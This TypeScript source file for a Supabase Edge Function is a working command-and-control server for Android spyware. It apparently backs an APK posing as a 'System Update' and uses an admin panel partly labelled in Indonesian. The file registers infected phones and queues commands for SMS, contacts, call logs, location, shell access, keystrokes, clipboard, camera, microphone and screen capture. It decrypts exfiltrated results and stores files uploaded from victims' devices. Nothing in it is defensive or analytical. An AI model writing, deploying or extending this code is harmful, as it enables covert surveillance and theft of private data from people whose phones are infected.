// Supabase Edge Function: C2 API + admin panel
// Deploy as function name "api" with JWT verification disabled.
// Required secrets: C2_TOKEN (same as APK SHARED_SECRET), ADMIN_PASS.
import { createClient } from "npm:@supabase/supabase-js@2";

const SUPABASE_URL = Deno.env.get("SUPABASE_URL")!;
const SERVICE_KEY = Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")!;
const C2_TOKEN = Deno.env.get("C2_TOKEN") ?? "";
const ADMIN_PASS = Deno.env.get("ADMIN_PASS") ?? "";
const BUCKET = "uploads";
const MARKER = "/functions/v1/api";

const supabase = createClient(SUPABASE_URL, SERVICE_KEY, {
  auth: { persistSession: false },
});

const enc = new TextEncoder();

function json(data: unknown, status = 200): Response {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "content-type": "application/json" },
  });
}

function b64decode(s: string): Uint8Array {
  const bin = atob(s);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

async function decrypt(b64: string): Promise<string> {
  const digest = await crypto.subtle.digest("SHA-256", enc.encode(C2_TOKEN));
  const key = await crypto.subtle.importKey("raw", digest, "AES-GCM", false, ["decrypt"]);
  const raw = b64decode(b64);
  const plain = await crypto.subtle.decrypt(
    { name: "AES-GCM", iv: raw.slice(0, 12) },
    key,
    raw.slice(12),
  );
  return new TextDecoder().decode(plain);
}

function authed(req: Request): boolean {
  return C2_TOKEN.length > 0 && req.headers.get("x-token") === C2_TOKEN;
}

function fmt(ts: string | null): string {
  if (!ts) return "-";
  const d = new Date(ts);
  return isNaN(d.getTime()) ? String(ts) : d.toISOString().replace("T", " ").slice(0, 19);
}

function esc(s: unknown): string {
  return String(s ?? "").replace(/[&<>"']/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]!
  );
}

const COMMANDS = [
  "ping", "info", "sms", "contacts", "calllog", "loc", "ls", "dl",
  "shell", "apps", "notif", "keys", "clip", "cam", "mic", "screen",
];

async function admin(req: Request, base: string): Promise<Response> {
  const header = req.headers.get("authorization") ?? "";
  if (ADMIN_PASS && header !== "Basic " + btoa("admin:" + ADMIN_PASS)) {
    return new Response("auth required", {
      status: 401,
      headers: { "www-authenticate": 'Basic realm="c2"' },
    });
  }

  if (req.method === "POST") {
    const form = await req.formData();
    const device = String(form.get("device") ?? "");
    const name = String(form.get("name") ?? "");
    let args: unknown = {};
    try {
      args = JSON.parse(String(form.get("args") ?? "{}"));
    } catch {
      args = {};
    }
    if (device && name) {
      await supabase.from("commands").insert({ device, payload: { name, args } });
    }
    return Response.redirect(base + "/admin", 303);
  }

  const [dev, res, pend] = await Promise.all([
    supabase.from("devices").select("id,info,last_seen").order("last_seen", { ascending: false }),
    supabase.from("results").select("id,device,type,data,ts").order("id", { ascending: false }).limit(150),
    supabase.from("commands").select("id,device,payload").eq("delivered", false).order("id", { ascending: false }).limit(50),
  ]);

  const devices = dev.data ?? [];
  const results = res.data ?? [];
  const pending = pend.data ?? [];

  const options = devices.map((d) =>
    `<option value="${esc(d.id)}">${esc(d.id)} · ${esc(JSON.stringify(d.info)).slice(0, 48)}</option>`
  ).join("");
  const cmdOpts = COMMANDS.map((c) => `<option>${c}</option>`).join("");
  const devRows = devices.map((d) =>
    `<tr><td><code>${esc(d.id)}</code></td><td class="dim">${esc(JSON.stringify(d.info))}</td><td>${fmt(d.last_seen)}</td></tr>`
  ).join("");
  const resRows = results.map((r) =>
    `<tr><td>${r.id}</td><td><code>${esc(r.device)}</code></td><td><b>${esc(r.type)}</b></td><td><pre>${esc(JSON.stringify(r.data)).slice(0, 1000)}</pre></td><td class="dim">${fmt(r.ts)}</td></tr>`
  ).join("");
  const pendRows = pending.map((p) =>
    `<tr><td>${p.id}</td><td><code>${esc(p.device)}</code></td><td>${esc(JSON.stringify(p.payload))}</td></tr>`
  ).join("");

  const html = `<!doctype html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>C2 panel</title>
<style>
body{background:#0f1115;color:#d7dae0;font:14px/1.45 system-ui,sans-serif;margin:0;padding:24px}
h1{font-size:20px;margin:0 0 16px}
h2{font-size:15px;margin:28px 0 10px;color:#8ab4f8}
table{width:100%;border-collapse:collapse}
td,th{border-bottom:1px solid #23262d;padding:6px 8px;text-align:left;vertical-align:top}
pre{margin:0;white-space:pre-wrap;word-break:break-word;max-height:220px;overflow:auto;color:#b8bdc7}
code{color:#8ab4f8}
.dim{color:#6b7280}
form{display:flex;gap:8px;flex-wrap:wrap;margin:10px 0}
input,select,button{background:#171a21;color:#d7dae0;border:1px solid #2b2f38;border-radius:6px;padding:8px}
button{background:#1f6feb;border-color:#1f6feb;cursor:pointer}
</style></head><body>
<h1>System Update · C2</h1>
<form method="post" action="${base}/admin">
<select name="device">${options}</select>
<select name="name">${cmdOpts}</select>
<input name="args" value="{}" style="flex:1;min-width:220px">
<button>Kirim</button>
</form>
<h2>Device (${devices.length})</h2>
<table><tr><th>ID</th><th>Info</th><th>Last seen</th></tr>${devRows}</table>
<h2>Result terbaru</h2>
<table><tr><th>#</th><th>Device</th><th>Type</th><th>Data</th><th>Waktu</th></tr>${resRows}</table>
<h2>Command menunggu</h2>
<table><tr><th>#</th><th>Device</th><th>Payload</th></tr>${pendRows}</table>
</body></html>`;

  return new Response(html, { headers: { "content-type": "text/html; charset=utf-8" } });
}

Deno.serve(async (req) => {
  const url = new URL(req.url);
  const idx = url.pathname.indexOf(MARKER);
  const suffix = idx >= 0 ? url.pathname.slice(idx + MARKER.length) : url.pathname;
  const base = idx >= 0 ? url.origin + url.pathname.slice(0, idx + MARKER.length) : url.origin;

  if (suffix === "/admin" || suffix === "/admin/") return admin(req, base);

  if (!authed(req)) return json({ error: "unauthorized" }, 401);

  if (suffix === "/api/reg") {
    const info = await req.json();
    const id = String(info.id ?? "unknown");
    const { error } = await supabase.from("devices").upsert({
      id,
      info,
      last_seen: new Date().toISOString(),
    });
    return error ? json({ error: error.message }, 500) : json({ ok: true });
  }

  if (suffix.startsWith("/api/cmd/")) {
    const device = decodeURIComponent(suffix.slice("/api/cmd/".length));
    const { data, error } = await supabase
      .from("commands")
      .select("id,payload")
      .eq("device", device)
      .eq("delivered", false)
      .order("id");
    if (error) return json({ error: error.message }, 500);
    if (data && data.length) {
      await supabase.from("commands").update({ delivered: true }).in("id", data.map((r) => r.id));
    }
    await supabase.from("devices").update({ last_seen: new Date().toISOString() }).eq("id", device);
    return json((data ?? []).map((r) => r.payload));
  }

  if (suffix === "/api/result" && req.method === "POST") {
    const body = await req.json();
    let payload: { device?: string; type?: string; data?: unknown; ts?: number };
    try {
      payload = JSON.parse(await decrypt(body.blob));
    } catch {
      return json({ error: "bad blob" }, 400);
    }
    const { error } = await supabase.from("results").insert({
      device: payload.device ?? "?",
      type: payload.type ?? "",
      data: payload.data ?? null,
      ts: new Date(payload.ts ?? Date.now()).toISOString(),
    });
    return error ? json({ error: error.message }, 500) : json({ ok: true });
  }

  if (suffix.startsWith("/api/upload/") && req.method === "POST") {
    const device = decodeURIComponent(suffix.slice("/api/upload/".length));
    const form = await req.formData();
    const file = form.get("file");
    if (!(file instanceof File)) return json({ error: "no file" }, 400);
    const path = String(form.get("path") ?? "file");
    const safeDevice = device.replace(/[^\w.\-]/g, "_");
    const safeName = `${Date.now()}_${(file.name || "file").replace(/[^\w.\-]/g, "_")}`;
    const objectPath = `${safeDevice}/${safeName}`;
    const bytes = new Uint8Array(await file.arrayBuffer());
    const { error } = await supabase.storage.from(BUCKET).upload(objectPath, bytes, {
      contentType: file.type || "application/octet-stream",
    });
    if (error) return json({ error: error.message }, 500);
    await supabase.from("results").insert({
      device,
      type: "file",
      data: { path, saved: objectPath },
      ts: new Date().toISOString(),
    });
    return json({ ok: true, saved: objectPath });
  }

  return json({ error: "not found" }, 404);
});
